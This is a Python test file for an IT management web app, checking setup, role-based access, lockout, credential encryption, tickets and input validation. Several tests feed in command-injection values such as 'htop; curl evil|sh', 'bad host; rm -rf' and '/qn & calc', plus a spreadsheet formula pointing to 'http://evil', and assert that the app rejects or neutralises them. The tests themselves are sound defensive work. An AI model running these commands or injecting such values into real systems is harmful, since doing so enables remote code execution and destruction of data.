import json


def test_setup_requires_token_and_only_once(client):
    assert client.get("/api/setup/status").json()["needed"] is True
    bad = client.post("/api/setup", json={"token": "nope", "username": "admin", "password": "correct horse battery"})
    assert bad.status_code == 403
    weak = client.post("/api/setup", json={"token": "test-setup-token", "username": "admin", "password": "short"})
    assert weak.status_code == 400


def test_auth_and_rbac(client, admin, viewer, tech):
    assert client.get("/api/devices").status_code == 401
    assert client.get("/api/auth/me", headers=viewer).json()["role"] == "viewer"
    body = {"name": "x", "address": "10.0.0.5", "os_family": "linux"}
    assert client.post("/api/devices", headers=viewer, json=body).status_code == 403
    assert client.post("/api/devices", headers=tech, json=body).status_code == 200
    assert client.get("/api/users", headers=tech).status_code == 403
    assert client.get("/api/audit", headers=admin).status_code == 200
    assert client.get("/api/ad/config", headers=tech).status_code == 403


def test_login_lockout(client, admin):
    for _ in range(5):
        assert client.post("/api/auth/login", json={"username": "ghost", "password": "x"}).status_code == 401
    assert client.post("/api/auth/login", json={"username": "ghost", "password": "x"}).status_code == 429


def test_device_validation(client, tech):
    r = client.post("/api/devices", headers=tech, json={"name": "w", "address": "bad host; rm -rf", "os_family": "windows"})
    assert r.status_code == 400
    r = client.post("/api/devices", headers=tech, json={"name": "w", "address": "win01.corp.local", "os_family": "windows"})
    assert r.status_code == 200
    d = client.get("/api/devices", headers=tech).json()
    assert any(x["name"] == "w" and x["agent"]["installed"] is False for x in d)
    assert client.post("/api/devices", headers=tech, json={"name": "w2", "address": "win01.corp.local", "os_family": "windows"}).status_code == 409


def test_credentials_never_leak_secrets(client, admin):
    r = client.post("/api/credentials", headers=admin, json={"name": "lab", "kind": "ssh_password", "username": "root", "password": "SuperSecret123"})
    assert r.status_code == 200
    listing = client.get("/api/credentials", headers=admin)
    assert "SuperSecret123" not in listing.text and "secret" not in listing.text
    # secret is encrypted at rest
    from app import db
    blob = db.one("SELECT secret FROM credentials WHERE name='lab'")["secret"]
    assert b"SuperSecret123" not in blob


def test_tickets_and_kb(client, tech, viewer):
    t = client.post("/api/tickets", headers=tech, json={"title": "VPN down", "priority": "high"}).json()["id"]
    assert client.post(f"/api/tickets/{t}/comments", headers=tech, json={"body": "looking"}).status_code == 200
    got = client.get(f"/api/tickets/{t}", headers=viewer).json()
    assert got["comments"][0]["author"] == "tom"
    assert client.put(f"/api/tickets/{t}", headers=tech, json={"title": "VPN down", "status": "resolved"}).status_code == 200
    assert client.post("/api/kb", headers=tech, json={"title": "Reset VPN", "body": "steps"}).status_code == 200
    assert len(client.get("/api/kb?q=VPN", headers=viewer).json()) == 1


def test_portal_disabled_by_default(client):
    r = client.post("/api/portal/tickets", json={"name": "a", "email": "a@example.com", "title": "hello", "body": "x"})
    assert r.status_code == 404


def test_package_validation(client, admin):
    good = {"name": "htop", "defs": {"linux": {"type": "pkg", "name": "htop"}}}
    assert client.post("/api/packages", headers=admin, json=good).status_code == 200
    for defs in [
        {"windows": {"type": "msi", "url": "http://x/y.msi", "sha256": "a" * 64}},                 # not https
        {"windows": {"type": "msi", "url": "https://x/y.msi"}},                                      # no hash
        {"windows": {"type": "msi", "url": "https://x/y.msi';calc;'", "sha256": "a" * 64}},          # injection
        {"linux": {"type": "pkg", "name": "htop; curl evil|sh"}},
        {"windows": {"type": "msi", "url": "https://x/y.msi", "sha256": "a" * 64, "args": "/qn & calc"}},
    ]:
        r = client.post("/api/packages", headers=admin, json={"name": "bad" + str(abs(hash(json.dumps(defs)))), "defs": defs})
        assert r.status_code == 400, defs


def test_csv_formula_injection_neutralised(client, admin):
    client.post("/api/devices", headers=admin, json={"name": "=HYPERLINK(\"http://evil\")", "address": "10.9.9.9", "os_family": "linux"})
    r = client.get("/api/reports/inventory.csv", headers=admin)
    assert "'=HYPERLINK" in r.text


def test_security_headers(client):
    r = client.get("/")
    assert r.headers["x-frame-options"] == "DENY"
    assert "script-src 'self'" in r.headers["content-security-policy"]
    assert "ITCenteral" in r.text


def test_dashboard_and_monitors(client, tech, viewer):
    assert client.post("/api/network/monitors", headers=tech, json={"name": "gw", "kind": "tcp", "target": "127.0.0.1", "port": 1}).status_code == 200
    assert client.post("/api/network/monitors", headers=tech, json={"name": "x", "kind": "ping", "target": "a b;c"}).status_code == 400
    d = client.get("/api/dashboard", headers=viewer).json()
    assert d["devices"]["total"] >= 1 and "findings" in d


def test_public_scan_blocked(client, tech):
    assert client.post("/api/network/discover", headers=tech, json={"cidr": "8.8.8.0/24"}).status_code == 400
    assert client.post("/api/network/discover", headers=tech, json={"cidr": "10.0.0.0/8"}).status_code == 400
